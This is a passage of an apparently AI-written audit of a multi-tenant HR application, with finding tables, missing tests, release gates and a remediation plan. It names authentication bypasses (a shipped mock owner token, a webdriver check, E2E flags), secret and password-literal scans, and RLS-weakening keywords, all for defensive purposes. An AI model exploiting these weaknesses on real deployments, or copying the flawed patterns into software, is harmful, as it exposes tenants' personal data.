| P2-21 | 5A | 3 | 2 | `services/connector_call_wrapper.py:122`; `sheets_client.py:193-224`; `calendar_client.py:165` | Wrapper retries 3 times and the Sheets adapter retries 3 inside it (up to 12 attempts); writes have no idempotency key; Calendar `requestId` is random per call; timeouts are not mapped. | Duplicate rows, emails and events, and unknown outcomes after a timeout. | Keep one retry layer, use a stable Calendar event id and an idempotent Sheets row key, and record intent before sending. |
| P2-22 | 5A, 5D | 3 | 2 | `gmail_client.py:110,116-121`; `drive_client.py:72,85-87`; `calendar_client.py:64,75-77`; `workflows/activities.py:428-433` | Google 403 quota and rate errors are treated as permanent; `int(Retry-After)` fails on an HTTP-date; `send_tenant_email_activity` returns `skipped` on `GmailDeliveryError` and never retries. | Invitations and expiry alerts are dropped silently on a quota error. | Read the error `reason` from the JSON body and retry rate-limit reasons; parse seconds and dates; make the email activity retry or surface failure. |
| P2-23 | 5B | 1, 2 | 4 | `apps/web/src/lib/auth-header.ts:1,9-18,50-66` | A hard-coded owner mock bearer and a `navigator.webdriver` bypass ship in the production bundle. | With P1-01, any automated browser gets owner access; it also publishes an owner identity in public JavaScript. | Move the mock into a test-only module swapped by the test config; add a CI check that the bundle contains no `mock:`. |
| P2-24 | 5B | 2 to 7 | 4 | `hooks/use-connectors.ts:36`; `providers/query-provider.tsx:9-18`; `components/layout/header.tsx:238` | Query keys include the org (33 of 37) but never the user; the connectors key has no org; the cache is never cleared on sign-out or switch. | On a shared computer the next user can see the previous user's cached data for about a minute. | Key by user and org, clear the cache on change, and do a full navigation on sign-out. |
| P2-25 | 5B | 4, 6 | 6 | `components/employees/add-employee-modal.tsx:53-58,112`; `components/attendance/post-lock-edit-modal.tsx` | `role=dialog` and `aria-modal` with only an Escape handler; no initial focus, trap or focus return; no dialog library. | Keyboard users can reach controls behind the modal (WCAG 2.4.3). | Use the shadcn/Radix Dialog or implement a trap; add keyboard tests. |
| P2-26 | 5B | all | 6 | `tailwind.config.ts:12`; 881 hex-literal classes (`#102C54` 403 times) | No design tokens; the light-blue palette differs from the charcoal and burnt-orange brief. | No dark mode or customer branding; a rebrand means 881 edits. | Define semantic tokens, replace literals mechanically, then decide the theme. |
| P2-27 | 5C | 3, 4, 6 | 2, 3 | `services/sheets_sync_service.py:204`; `endpoints/connectors.py:596,653`; `mcp/sheets_mcp.py:118` | The sync queue and drift reconcile are only called manually; no workflow mentions Sheets. | The sheet stays stale and the queue grows until someone presses a button. | Per-tenant Temporal schedule that drains with backoff, plus a nightly reconcile with alerting. |
| P2-28 | 5C | 3, 6 | 2 | `sheets_sync_service.py:259-262,288-290,326-340`; `db/session.py:42,56-57` | Network calls inside an open transaction holding `SKIP LOCKED` locks, one API call per row, a 600 per minute limit above Google's documented per-user write quota; a non-429 error rolls back rows already appended. | Slow drains, held connections, and duplicate rows after a mid-batch failure. | Commit `processing` first, append many rows per call, mark complete in a short second transaction, dedupe by a stable row key. |
| P2-29 | 5C | 2 to 7 | 6 | `components/onboarding/step3-company-structure.tsx:140,197`; app-wide counts | 2 `aria-invalid` and 2 `aria-describedby` for 78 inputs; errors appear in banners. | Screen-reader users do not get field-level errors (WCAG 3.3.1, 3.3.3, 4.1.3). | Shared `FormField` with label, error id, `aria-invalid` and `aria-describedby`; add axe form tests. |
| P2-30 | 5D | 3, 4, 7 | 1, 6 | `app/(dashboard)/page.tsx:524-560`; `stores/connector-store.ts:3-18`; `hooks/use-connectors.ts:46-52,58`; `app/(dashboard)/settings/page.tsx:82,85,201`; `components/layout/header.tsx:258` | Hard-coded demo counts, a mock 'connected' connector with a developer email as initial and offline state, demo tenant fallbacks, default role `owner` while unknown. | Customers see fake numbers and a false connected status, so they do not reconnect while emails fail. | Remove all demo fallbacks; show explicit offline, unknown and not-connected states; start the store empty. |
| P2-31 | 5D | 4, 5 | 3, 4 | `services/storage_helper.py:31,48-49,229-270`; `services/policy_service.py:150-165` | Only local disk (`.local_storage`) or Google Drive; no object storage, encryption, checksum or file mode. | A Cloud Run API instance and a separate worker do not share a disk; identity scans are stored as plain bytes; Drive choice ties ingestion to P1-06. | Add a GCS or S3 provider with server-side encryption, optional application encryption for identity documents, and a SHA-256 verified on read. |
| P2-32 | 5D | 5 | 2 | `services/policy_ingestion_service.py:100-160`; `services/policy_service.py:178-181` | CPU-bound parsing and chunking run directly in `async def` (no `to_thread` or pool anywhere in `app/`); a storage read happens after the `PROCESSING` flush. | A large file stalls every request or activity on that process, and I/O runs inside an open transaction. | Commit state before reading and run parse and chunk in `asyncio.to_thread` or a process pool with a timeout. |

### P3: Refinements and best practices (27)

| ID | Source | Stage(s) | Dim | Location | Core problem and evidence | Enterprise impact | Concrete fix |
| --- | --- | --- | --- | --- | --- | --- | --- |
| P3-01 | 1 | 4, 5 | 1 | `services/policy_stub_service.py` (244 lines, no callers); `policy_lifecycle.py:22,76`; `models/policy_document.py:59` | The stub upload service is unused but the `queued_stub` status survives. | Dead code and a stale state in the lifecycle. | Delete the service and remove the status through a migration. |
| P3-02 | 1 | 4 | 4 | `services/employee_service.py:234-239` | Employee search does not escape `%` and `_` and has no trigram index. | Wildcard scans and slow searches. | Escape the term and add a trigram index. |
| P3-03 | 1 | 0 | 3 | `.env.example` | `FIELD_ENCRYPTION_KEY` is blank, so `make seed` crashes with `MissingKeyError` (reproduced). | Setup friction. | Generate a dev key in `make setup`. |
| P3-04 | 1 | 1, 3 | 4 | `app/main.py:72-73`; `core/security.py:44-55` | CORS allows `X-Tenant-ID` and `X-E2E-Test`; the legacy `get_current_tenant` trusts an unvalidated header. | Dead attack surface in non-production. | Remove both headers and delete the legacy dependency. |
| P3-05 | 1 | 1 | 4 | `apps/web/src/middleware.ts:20-33` | Any request skips auth when two E2E env flags are set. | A misconfigured production deploy bypasses sign-in. | Fail startup if the flags are set with `NODE_ENV=production`. |
| P3-06 | 1 | 0 | 4 | `uv.lock` (`filelock 3.32.7`) | `pip-audit` reports 13 advisories (fixes 4.0.9 or 4.2.1) on a transitive dependency. | Possible vulnerable tooling dependency; impact unconfirmed. | Check applicability and bump. |
| P3-07 | 1 | 0, 2 | 4 | `core/clerk.py:23`; seed data | A personal Gmail address is hard-coded in source in a public repo. | Privacy exposure. | Replace with an example domain. |
| P3-08 | 1 | 0 | 1 | `AGENTS.md` | States ADRs 001-007 while 001-010 exist; stage numbering differs from the roadmap. | Confusing instructions to AI tools. | Update the ADR range and stage plan. |
| P3-09 | 2 | 6 | 2 | `services/leave_service.py:525-562` | The outbox once-check is select-then-insert on `payload->>'leave_request_id'` with no unique or expression index. | Serialized by the row lock today; fragile and slow as the table grows. | Add a unique or expression index and insert-on-conflict. |
| P3-10 | 2 | 6 | 6 | `services/leave_service.py:1509-1510` | Multi-day leave creates one timed event from the first day 09:00 to the last day 17:00. | Weekends and holidays appear blocked. | Create all-day events per working day. |
| P3-11 | 2 | 2 | 4 | `services/approval_service.py:230-234` | An owner can approve their own request. | No maker-checker control before payroll approval. | Add a per-tenant maker-checker setting. |
| P3-12 | 3 | 2 | 4 | `core/security.py:214,220,333,365`; `services/approval_service.py:236` | User emails are written to warning logs. | Personal data in logs. | Log user ids instead. |
| P3-13 | 4 | 0 | 3 | `apps/api/scripts/seed.py` | No environment guard. | Running it against production creates demo tenants and the cross-company HR-head user. | Refuse unless `ENVIRONMENT` is development or test. |
| P3-14 | 4 | all | 3 | All migrations (111 non-concurrent `create_index`, e.g. `0009_tenant_kill_switch.py:57`) | Index builds take write locks. | Blocking upgrades once tables are large. | Use `CREATE INDEX CONCURRENTLY` outside a transaction for large tables. |
| P3-15 | 4 (corrected 5D) | 1, 2 | 1 | `workflows/activities.py:38-52,55-123,340-370` | Demo activities (`greeting_activity`, `schedule_interview_activity`, dummy approval actions) are dead code. They are guarded: `_require_fake_integrations` raises a non-retryable error when `USE_FAKE_INTEGRATIONS=false`. This is not an active production risk. | Clutter only. | Delete them or register them in test code only. |
| P3-16 | 5A | 3 | 6 | `integrations/google/calendar_client.py:99,160-165` | Every event requests a Google Meet link and uses a fixed time zone. | Unneeded links on leave events; tenants cannot set a zone. | Make Meet optional and the zone per tenant. |
| P3-17 | 5A | 3 | 2 | `integrations/google/drive_client.py:158,238-249` | Upload puts the raw `mime_type` in the multipart header; `list_files` ignores `nextPageToken`. | Malformed uploads and truncated lists. | Use the normalised type and page through results. |
| P3-18 | 5A | 6, 7 | 2 | `workflows/leave_request_workflow.py:58-86`; `workflows/activities.py` (`send_leave_reminder_activity`) | Signals are last-write-wins (a cancel beats an approval that arrived first); the reminder activity has no idempotency key. | Duplicate reminder emails and surprising outcomes on racing signals. | Guard signal transitions and add idempotency keys. |
| P3-19 | 5A | 3 | 2 | `integrations/google/gmail_client.py` (`build_mime_message`) | An invalid character in a recipient or subject raises `HeaderParseError` (checked on Python 3.13) instead of `GmailDeliveryError`. | Unmapped errors reach callers. | Validate with `EmailStr` and map the error. |
| P3-20 | 5A | 3 | 7 | `integrations/factory.py:16-19` | Fake connectors are process-wide singletons shared across tenants; fakes only inject 401, 429, 503 and delivery errors. | Tenant-scoping mistakes and the defects in P1-06, P2-20 and P2-22 cannot be caught in fake mode. | Per-tenant fakes and fault-injection parity with the real adapters. |
| P3-21 | 5B | all | 6 | `apps/web/src/lib/format.ts:1-18`; `app/layout.tsx:40` | Dates use `Asia/Karachi` and `en-GB`; `<html lang="en">` is fixed and Urdu text has no `lang`. | Wrong times for other zones; Urdu is mispronounced by screen readers (WCAG 3.1.2). | Tenant and user time zone and locale; mark Urdu spans with `lang`. |
| P3-22 | 5B | 7 | 6 | `components/chat/chat-composer.tsx` | No length limit or counter, while the backend rejects over 4,000 characters. | The error appears only after sending. | Add a limit and counter. |
| P3-23 | 5B | all | 2, 6 | `apps/web/src/lib/api-request.ts` (`triggerBrowserBlobDownload`, `apiRequest`) | The object URL is revoked right after `click()`; requests have no timeout or abort. | Cancelled downloads in some browsers and forever-spinning requests. | Defer the revoke and add timeouts. |
| P3-24 | 5B | 4 | 6 | `components/employees/employee-profile-drawer.tsx:901-902`; `policies/policy-upload-form.tsx:13,61` | Document upload has `accept` but no size check, unlike policy upload. | A late 413 after a large upload. | Validate size and type before upload. |
| P3-25 | 5C | 5 | 2 | `services/policy_parser.py:313-338` | The OCR helper reopens the PDF per page, renders at a fixed scale with no pixel cap, calls Tesseract with no timeout and swallows every exception silently. | Slow scans and invisible failures. | One open document, a timeout, a pixel cap and logging. |
| P3-26 | 5D | 6 | 6 | `components/leave/leave-attendance-config-panel.tsx:207-209,377,410`; `schemas/leave_config.py:124-129` | Empty or invalid numbers become 0 and the backend accepts 0. | A typo silently creates a zero-allowance leave type. | Validate input and require a positive value or a confirmation. |
| P3-27 | 5D | 6 | 2 | `workflows/leave_accrual_workflow.py:61-65` | The accrual month comes from execution time with a hard-coded UTC+5 offset (reasoned from the code, not reproduced). | A run delayed past midnight could accrue the wrong month and never accrue the missed one. | Pass the scheduled time into the workflow and use the tenant time zone. |

## 5. Unified missing test cases checklist

### 5.1 Security, auth, multi-tenancy and RBAC

1. Startup refuses to boot when `ENVIRONMENT` is unset or invalid (P1-01).
2. Mock tokens return 401 in staging and production, and the production web bundle contains no `mock:` (P1-01, P2-23).
3. A migration scan fails on any quoted `PASSWORD` literal (P0-01).
4. A manager reading a non-report's CNIC and contract gets 403, and a manager PATCHing a non-report's email or manager gets 403 (P1-03, P2-08).
5. An unverified email cannot link to an employee record (P2-02).
6. The app role cannot update or delete `chat_messages` and other append-only tables (P2-06).
7. Hermetic per-test tenants for every negative-membership case (P2-04).
8. Per-role directory visibility tests for Employee, Manager and HR (P2-09).
9. Clerk issuer, JWKS and authorized-party requirements are enforced at startup (P2-01).

### 5.2 AI reliability, Policy Brain and ingestion

1. A draft with `abstained=true`, a long answer and no citations ends in the refusal path with a ticket (P1-04).
2. A cited chunk that does not support a stated number is rejected (P1-05).
3. A multi-tenant recall test with at least 12 tenants where one is small (P1-02).
4. Chunker fixtures: numbered lists, nested lists, Urdu numbered clauses, ALL-CAPS labels, a 25,000-character unbroken paragraph (P1-08, P2-18).
5. 30 natural English and Urdu personal-data phrasings for the classifier (P1-09).
6. Eval cases with exact expected numbers and refusals, a nightly real-model run and a latency budget (P2-11).
7. A ticket-flood test for repeated abstentions (P2-12).
8. Oversized and many-page uploads are rejected or time out cleanly (P2-13, P2-32).

### 5.3 Connectors, sync and Temporal workflows

1. `invalid_grant` inside a 200 body for Drive, Sheets and Calendar must not trip the breaker (P1-06).
2. A formula in every synced field is stored as text, and the contract fixture asserts `RAW` (P1-07).
3. Drive and Sheets inputs with apostrophes and slashes work (P2-20).
4. A 403 quota response is retried and a date-form `Retry-After` is parsed (P2-22).
5. Timeout and success-then-timeout cases do not duplicate rows, emails or events (P2-21).
6. A Calendar failure during approval is retried through the outbox (P2-10).
7. 1,200 tenants pass through expiry and accrual workflows (P2-17).
8. Workflow outage: activities retry beyond six seconds and a failed workflow compensates and alerts (P2-19).
9. Sheets queue drains on a schedule and survives a mid-batch failure without duplicates (P2-27, P2-28).
10. The Temporal test binary is cached in CI and tests run offline (P2-05).
11. Fake adapters get fault-injection parity with the real ones (P3-20).

### 5.4 Backend data integrity and operations

1. A locked attendance row cannot be changed by any writer without an approved edit (P2-14).
2. `seed.py` refuses to run outside development and test (P3-13).
3. `reconcile_drift` compares against the real `employees` table and never writes invented ids (P1-10).
4. Storage round trip with checksum verification, and an object-storage provider test (P2-31).

### 5.5 Frontend end-to-end, cache isolation and accessibility

1. One unmocked browser journey per stage from 5 to 7 against a seeded backend (P2-15).
2. React Query cache is cleared and keyed per user and org on switch and sign-out (P2-24).
3. Keyboard tests for every modal: initial focus, trap, Escape, focus return (P2-25).
4. `@axe-core/playwright` on every page and form, with field-level error association (P2-15, P2-29).
5. The UI shows explicit offline and not-connected states, never demo data (P2-30).
6. The composer enforces the 4,000 character limit and uploads validate size (P3-22, P3-24).

## 6. Final prioritized pre-Stage-8 remediation plan and release gates

### Release gates

| Gate | Findings that must be closed first |
| --- | --- |
| (a) Any non-local deployment | P0-01, P1-01, P1-03, P1-06, P1-07, P1-10 (endpoint disabled at minimum), P2-01, P2-07, P2-23, P2-30, P2-31 (object storage), P3-05, P3-13 |
| (b) Starting Stage 8 | All of Phase 1 (P0-01, P1-01, P1-03, P1-04, P1-06, P1-07, P1-10 endpoint disabled, P2-08, P2-23), plus a decision on stage numbering between `CLAUDE.md` and the roadmap |
| (c) Starting Payroll | P2-14 (database month-lock trigger), P3-11 (maker-checker), P2-17 (tenant paging), P3-27 (accrual month), P2-19 (workflow compensation), P1-10 fully rebuilt |
| (d) Onboarding multiple paying customers | P1-02, P1-05, P1-08, P1-09, P2-09, P2-11, P2-17, P2-24, P2-27, P2-28, P2-31 |

### Ordered execution roadmap

**Phase 1: P0 and blockers (do first, one finding per commit)** P0-01, P1-01, P1-03, P1-04, P1-06, P1-07 (with the contract test update at `test_google_contract_fixtures.py:213`), P1-10 (disable the reconcile endpoint now; rebuild in Phase 2), P2-08, P2-23. Fix P1-06 and P1-07 in the same pull request as the Phase 3 adapter items P2-20 to P2-22, since they touch the same files.

**Phase 2: regressions, architecture and AI reliability** P1-02, P1-05, P1-08 (including the ALL-CAPS case), P1-09, P1-10 (rebuild from `employees`), P2-01, P2-02, P2-03, P2-10, P2-14, P2-17, P2-19, P2-27, P2-28.

**Phase 3: tests, performance and UX** P2-04, P2-05, P2-06, P2-07, P2-09, P2-11, P2-12, P2-13, P2-15, P2-16, P2-18, P2-20, P2-21, P2-22, P2-24, P2-25, P2-26, P2-29, P2-30, P2-31, P2-32.

**Phase 4: hardening and final sign-off** P3-01 to P3-27, then the exit checks below.

Every one of the 70 findings appears in exactly one phase (P1-10 appears in Phases 1 and 2 as a disable-then-rebuild).

### Pre-Stage-8 sign-off exit criteria

All of these must pass on a clean checkout:

1. `uv run ruff check apps/api` and `uv run ruff format --check apps/api` pass.
2. `uv run alembic upgrade head` succeeds on an empty database, `alembic downgrade base` then `upgrade head` succeeds, and a scan finds no `PASSWORD '` literal in migrations or init scripts.
3. `uv run --package agentic-hr-api pytest apps/api/tests -q` reports zero failures with the Temporal test binary cached (no network at test time), from a fresh database with hermetic tenants.
4. The startup test suite passes: an unset `ENVIRONMENT` refuses to boot and mock tokens are rejected in staging and production.
5. The multi-tenant recall test (12 or more tenants) meets at least 90 percent recall at 5 for the smallest tenant.
6. The Stage 7 eval run against the real model shows exact-number and refusal assertions passing on all 18 questions plus the 30 classifier phrasings, 100 percent valid citations, at least 90 percent correct abstentions, and a recorded p95 latency against an agreed budget.
7. `pnpm --filter @agentic-hr/web typecheck`, `lint` and `test` pass; `pnpm --filter @agentic-hr/web test:e2e` passes with one unmocked journey per stage 5 to 7 and zero serious axe violations; a `next build` output scan finds no `mock:` string.
8. `pnpm audit --prod` and `uvx pip-audit` report no applicable advisories, and a secret scan (`gitleaks`) over the full history is clean.
9. The live-schema catalog checks still hold: forced RLS on every tenant table, no write policy without a check, `security_invoker` views, no `TRUNCATE` for the app role, no update or delete on append-only tables, and a trigger on locked attendance rows.
10. A real-employee `reconcile_drift` test passes against the `employees` table, and a Sheets formula test passes with `RAW` writes.

## 7. Consolidated file inspection coverage manifest and verified-clean ledger

### Verified runtime checks executed (Parts 1 to 5D)

| Check | Result |
| --- | --- |
| `git clone` of the repository | Succeeded after it was made public (the first attempts failed) |
| `uv sync --all-packages` | Succeeded |
| `ruff check apps/api` | Pass |
| `ruff format --check apps/api` | Pass (255 files) |
| PostgreSQL 16, pgvector 0.6.0 and Redis installed locally; `alembic upgrade head` | All 18 migrations (0001 to 0018) applied cleanly (your Docker image uses pgvector 0.8.0) |
| `scripts/seed.py` | Failed until `FIELD_ENCRYPTION_KEY` was set (P3-03), then succeeded |
| `pytest apps/api/tests` on an unseeded database | Many errors from missing seed data (P2-04) |
| `pytest apps/api/tests` on a seeded database | 370 passed, 18 failed: 17 blocked by the Temporal test-server download (P2-05), 1 invalid isolation test (P2-04, reproduced alone and by a direct script) |
| `pnpm install`, `pnpm --filter web typecheck`, `lint` | Pass |
| `pnpm --filter web test` (Vitest) | 67 of 67 passed (12 files) |
| `pnpm audit --prod` | No known vulnerabilities |
| `pip-audit` on the resolved API requirements | 13 advisories on `filelock 3.32.7` (P3-06) |
| Live-schema catalog queries | RLS, policies, views, `SECURITY DEFINER` functions and grants verified |
| AST scan of the API | 138 endpoints; only health and OAuth callbacks lack an auth dependency |
| Probes with mock transports and direct calls | MIME header test, Drive `invalid_grant` in a 200 body, Drive apostrophe query, Sheets formula passthrough with `USER_ENTERED` |
| Parser, chunker and classifier experiments | List and ALL-CAPS loss, 25,000-character paragraph, 600-row table, decimals, 13 classifier phrasings |

### Verified-clean controls register

- **Database isolation:** all tenant tables have forced RLS with four tenant-scoped policies each; only `roles` and `alembic_version` lack RLS; no write policy is missing a check; all 16 views are `security_invoker`; the 3 `SECURITY DEFINER` functions pin `search_path`; the app role has no `TRUNCATE`; `audit_logs` allows insert and select only; later migrations did not weaken RLS (searched for `NO FORCE`, `DISABLE ROW`, `BYPASSRLS`, `SUPERUSER`, `TO PUBLIC`); every migration has a downgrade; the kill-switch policy only lets a session change its own tenant.
- **Authorization:** 138 endpoints are guarded except health and two OAuth callbacks; the OAuth callback validates a signed state; chat sessions have owner checks; leave decisions are limited to the assigned approver, escalated approver, HR roles and owner, with no self-decision; the policy preview endpoint enforces visibility and lifecycle and returns 404 otherwise; ticket internal notes are filtered in the API and the UI; HR-only pages show Access Restricted and the backend enforces the same rules.
- **Secrets and crypto:** connector refresh tokens use AES-256-GCM envelope encryption; no secret patterns were found in tracked files; the production config validator rejects unsafe values when an environment is set.
- **Integrations:** outbound HTTP goes only to fixed Google endpoints with timeouts (no SSRF surface); header injection in the MIME builder is blocked on Python 3.13; the call wrapper enforces read-only mode, the circuit breaker, a Redis rate limit and audit on writes.
- **AI pipeline:** retrieval applies tenant, visibility and lifecycle filters in SQL before ranking; tools take the user from the server session; the grader fails closed; the embedding path normalises vectors, uses retrieval task types and bounds retries; the parser uses pdfplumber (no AGPL library), keeps tables atomic and strips repeated headers without removing real headings; the Urdu normaliser and page quality scorer work; a 600-row table split into 24 chunks of at most 594 tokens with repeated headers; decimals are not split at sentence ends; publish needs approval and embeddings are reused by content hash.
- **Workflows and queues:** both read workflows use only workflow APIs (deterministic); the SLA workflow restarts on reopen; accrual is idempotent per tenant under RLS; the Sheets queue claims with `SKIP LOCKED` and does not count a 429 as a retry; Excel import is limited to 5 MB and 500 rows and neutralises formula characters.
- **Frontend:** `tsc`, ESLint and 67 unit tests pass; zero `eslint-disable`, zero `@ts-ignore` and 2 `any`; no unsafe HTML sinks or browser storage; generated contracts with a CI drift check; the chat stream aborts correctly and separates offline from HTTP errors; 12 of 12 tables have overflow wrappers; 93 label associations for 78 inputs; toasts use `aria-live`; settings tabs support arrow keys; approve and reject buttons are protected against double submit; Go Live uses an idempotency key; no `console.*` calls.

### Files and areas audited (Parts 1 to 5D)

- **Docs and config:** `CLAUDE.md`, `AGENTS.md`, `README`, `Makefile`, `docker-compose.yml`, `.env.example`, `scripts/init-db.sql`, `.github/workflows/ci.yml`, `docs/stage-7-eval-results-real.md`, ADR 010.
- **Database:** the live schema, migration 0003, 0009, 0015, 0016 and 0017 in the relevant parts, and a security scan of all 18.
- **Backend core:** `core/config.py`, `clerk.py`, `security.py`, `model_gateway.py`, `untrusted.py`, `main.py`, `rate_limit` usage, `encryption.py` (key handling).
- **Backend services:** `policy_search_service.py`, `policy_service.py`, `policy_ingestion_service.py` (first half), `policy_parser.py`, `policy_chunker.py`, `policy_brain_graph.py`, `policy_brain_grader.py`, `policy_brain_tools.py`, `chat_service.py`, `leave_service.py`, `attendance_service.py`, `employee_service.py`, `employee_document_service.py`, `approval_service.py`, `ticket_service.py` (note filtering), `sheets_sync_service.py`, `connector_call_wrapper.py`, `connector_service.py` (refresh and breaker), `storage_helper.py`, `drive_service.py`.
- **Integrations and workflows:** `integrations/base.py`, `factory.py`, all four Google adapters and fakes, `leave_request_workflow.py`, `ticket_sla_workflow.py`, `leave_accrual_workflow.py`, `document_expiry_workflow.py`, `policy_ingestion_workflow.py`, and the activity definitions and long bodies in `activities.py`.
- **Frontend:** `lib/auth-header.ts`, `api-request.ts`, `format.ts`, hooks `use-current-user.ts`, `use-chat.ts`, `use-connectors.ts`, `stores/connector-store.ts`, `providers/query-provider.tsx`, `middleware.ts`, `citation-chips.tsx`, `chat-message-bubble.tsx`, modals, `sidebar.tsx`, `settings/page.tsx` (selected parts), the dashboard home fallback code, onboarding steps (selected), the leave rules panel (selected), `components/ui/`, and measured counts across all pages.
- **Tests:** the full backend suite was run and `test_multi_tenant_isolation.py`, `isolation_harness.py`, `test_google_contract_fixtures.py` and `test_sheets_sync_and_drift.py` were read in the relevant parts; the web unit tests were run and the E2E specs were counted and inspected for mocks.

### Remaining unaudited files and suites that could not run

**Not read in full (narrow tail):**

- the second half of `policy_ingestion_service.py` beyond structure (embedding and finalize bodies)
- `scan_tenant_expiring_documents_activity` and `verify_approval_record_activity` in `activities.py`
- the Policy Check Engine module, the backend wizard and onboarding service, the MCP tool modules (callers only), `encryption.py` key rotation, and `docs/oauth-scopes.md`
- the migration bodies other than those listed above (scanned by search only), and the rest of `seed.py`
- most of `employee-profile-drawer.tsx`, `policies/page.tsx`, `policies/[id]/preview/page.tsx`, the bulk of `ticket-detail-drawer.tsx` and the dashboard home page, and the bodies of `use-leave`, `use-policies`, `use-employees` and `use-tickets` (checked for query keys and patterns only)

**Not run in this environment:**

- Playwright browser tests (browsers could not be installed), so no keyboard or screen-reader testing
- a live Temporal server (17 workflow tests failed on the test-server download)
- real-model evals, `next build` and any production-mode run

The narrow tail above is the only known blind spot. The patterns in everything read suggest the unread frontend files would add P2 and P3 items, and I recommend re-auditing the files changed by Phases 1 and 2 before Stage 8 sign-off.
